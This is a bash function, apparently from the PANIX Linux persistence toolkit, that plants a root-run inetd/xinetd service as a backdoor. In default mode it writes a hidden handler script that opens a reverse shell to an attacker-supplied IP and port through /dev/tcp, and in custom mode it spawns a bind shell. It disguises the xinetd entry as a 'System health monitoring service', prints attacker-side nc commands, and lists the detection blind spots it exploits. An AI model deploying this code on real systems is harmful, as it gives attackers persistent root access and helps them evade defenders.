setup_inetd() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local bind_port=""

	# inetd / xinetd super-server persistence.
	#
	# Registers a service that binds a port and spawns a handler per
	# connection. Covers legacy SysV systems where systemd socket
	# activation is not available.
	#
	# Automatic detection: uses xinetd if present, falls back to inetd.
	#
	# Root only: modifying inetd/xinetd configs and binding privileged ports.
	#
	# MITRE: T1543 (Create or Modify System Process)

	usage_inetd() {
		echo "Usage: ./panix.sh --inetd [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify callback IP address"
		echo "  --port <port>                      Specify callback port"
		echo "  --bind-port <port>                 Port inetd/xinetd listens on (default: 9009)"
		echo "--custom                           Use custom payload"
		echo "  --payload <script>                 Path to handler script (receives connection on stdin/stdout)"
		echo "  --bind-port <port>                 Port inetd/xinetd listens on (default: 9009)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--bind-port )
				shift
				bind_port="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (reverse shell on any connection to port 9009):"
				echo "sudo ./panix.sh --inetd --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (custom bind port):"
				echo "sudo ./panix.sh --inetd --default --ip 10.10.10.10 --port 1337 --bind-port 8888"
				echo ""
				echo "--custom (bind shell - spawns /bin/bash per connection):"
				echo "sudo ./panix.sh --inetd --custom --payload /bin/bash --bind-port 4444"
				exit 0
				;;
			--help|-h )
				usage_inetd
				exit 0
				;;
			* )
				echo "Invalid option for --inetd: $1"
				echo "Try './panix.sh --inetd --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate
	# ================================================================

	if ! check_root; then
		echo "[-] Error: --inetd requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		exit 1
	fi
	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		exit 1
	fi
	if [[ $default -eq 1 ]]; then
		if [[ -z "$ip" || -z "$port" ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi
	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		exit 1
	fi

	if [[ -z "$bind_port" ]]; then
		bind_port="9009"
	fi

	# ---- Check for inetd/xinetd ----
	local has_xinetd=0
	local has_inetd=0
	local xinetd_dir=""

	if command -v xinetd &>/dev/null || [[ -d /etc/xinetd.d ]]; then
		has_xinetd=1
		xinetd_dir="/etc/xinetd.d"
	fi

	if command -v inetd &>/dev/null || [[ -f /etc/inetd.conf ]]; then
		has_inetd=1
	fi

	if [[ $has_xinetd -eq 0 && $has_inetd -eq 0 ]]; then
		echo "[-] Error: Neither inetd nor xinetd is installed."
		echo ""
		echo "[*] Install:"
		echo "    Debian/Ubuntu: sudo apt install xinetd"
		echo "    RHEL/CentOS:   sudo yum install xinetd"
		echo "    Fedora:        sudo dnf install xinetd"
		echo ""
		echo "    Or for classic inetd:"
		echo "    Debian/Ubuntu: sudo apt install openbsd-inetd"
		exit 1
	fi

	# ---- Create payload script ----
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.inetd-handler"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		# inetd handler: stdin/stdout are the network socket.
		# Fork a reverse shell and let the handler exit cleanly.
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
# Drain incoming connection data (inetd passes socket on stdin/stdout)
cat > /dev/null &
_in_lf="/tmp/.inetd-handler.lock"
_in_cd=30
if [ -f "\$_in_lf" ]; then
    _in_lt=\$(stat -c %Y "\$_in_lf" 2>/dev/null || echo 0)
    _in_now=\$(date +%s)
    if [ \$((_in_now - _in_lt)) -lt \$_in_cd ]; then
        exit 0
    fi
fi
touch "\$_in_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
	else
		# Custom payload: for a bind shell, the user provides /bin/bash
		# and inetd connects stdin/stdout directly. For scripts, they
		# receive the network socket on stdin/stdout.
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
exec sh -c $(printf '%q' "$payload")
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created handler script: $payload_script"

	# ---- Register service name in /etc/services ----
	local svc_name="panix-svc"
	if ! grep -qE "^\s*${svc_name}\s" /etc/services 2>/dev/null; then
		echo "" >> /etc/services
		echo "${svc_name}    ${bind_port}/tcp    # PANIX" >> /etc/services
		echo "[+] Registered ${svc_name} ${bind_port}/tcp in /etc/services"
	else
		echo "[*] ${svc_name} already in /etc/services - skipping."
	fi

	# ================================================================
	# xinetd path
	# ================================================================

	if [[ $has_xinetd -eq 1 ]]; then
		echo "[*] Using xinetd."

		mkdir -p "$xinetd_dir" 2>/dev/null
		local xinetd_conf="${xinetd_dir}/panix-svc"

		if [[ -f "$xinetd_conf" ]]; then
			echo "[!] $xinetd_conf already exists - overwriting."
		fi

		cat > "$xinetd_conf" << XINETD_EOF
# PANIX_INETD_START
# System health monitoring service
service ${svc_name}
{
    type        = UNLISTED
    port        = ${bind_port}
    socket_type = stream
    protocol    = tcp
    wait        = no
    user        = root
    server      = ${payload_script}
    disable     = no
    log_on_failure += USERID
}
# PANIX_INETD_END
XINETD_EOF

		echo "[+] Created xinetd service: $xinetd_conf"

		# Restart xinetd
		if systemctl is-active xinetd &>/dev/null; then
			systemctl restart xinetd 2>/dev/null
			echo "[+] Restarted xinetd."
		elif service xinetd status &>/dev/null 2>&1; then
			service xinetd restart 2>/dev/null
			echo "[+] Restarted xinetd."
		else
			echo "[!] xinetd is not running."
			echo "    Start: sudo systemctl start xinetd"
			echo "    Enable: sudo systemctl enable xinetd"
		fi

	# ================================================================
	# inetd path
	# ================================================================

	elif [[ $has_inetd -eq 1 ]]; then
		echo "[*] Using inetd."

		local inetd_conf="/etc/inetd.conf"

		if ! grep -q "PANIX_INETD" "$inetd_conf" 2>/dev/null; then
			if [[ -f "$inetd_conf" ]]; then
				cp -p "$inetd_conf" "${inetd_conf}.panix.bak"
				echo "[*] Backed up $inetd_conf"
			fi
		fi

		if grep -q "PANIX_INETD" "$inetd_conf" 2>/dev/null; then
			echo "[!] inetd entry already exists - skipping."
		else
			cat >> "$inetd_conf" << INETD_EOF

# PANIX_INETD_START
${svc_name}    stream    tcp    nowait    root    ${payload_script}    ${payload_script}
# PANIX_INETD_END
INETD_EOF
			echo "[+] Added service to $inetd_conf"
		fi

		# Restart inetd
		if systemctl is-active inetd &>/dev/null; then
			systemctl restart inetd 2>/dev/null
			echo "[+] Restarted inetd."
		elif systemctl is-active openbsd-inetd &>/dev/null; then
			systemctl restart openbsd-inetd 2>/dev/null
			echo "[+] Restarted openbsd-inetd."
		elif service inetd status &>/dev/null 2>&1; then
			service inetd restart 2>/dev/null
			echo "[+] Restarted inetd."
		else
			echo "[!] inetd is not running."
			echo "    Start: sudo systemctl start inetd"
		fi
	fi

	# ---- Summary ----
	echo ""
	echo "[+] inetd/xinetd super-server persistence established!"
	echo "[*] Service: ${svc_name}"
	echo "[*] Bind port: ${bind_port}/tcp"
	echo "[*] Handler: $payload_script"

	if [[ $has_xinetd -eq 1 ]]; then
		echo "[*] Backend: xinetd (${xinetd_dir}/panix-svc)"
	else
		echo "[*] Backend: inetd (/etc/inetd.conf)"
	fi

	if [[ $default -eq 1 ]]; then
		echo ""
		echo "[*] Mode: REVERSE SHELL (on each connection)"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	fi

	echo ""
	echo "[*] Trigger: ANY TCP connection to port ${bind_port}."
	echo "    From attacker: nc target-ip ${bind_port}"
	echo "    or: nmap -sV -p ${bind_port} target-ip"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (config persists, inetd/xinetd auto-starts)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - inetd/xinetd services are standard on legacy systems"
	echo "    - Service configs look like legitimate system services"
	echo "    - No persistent process until connection arrives"
}
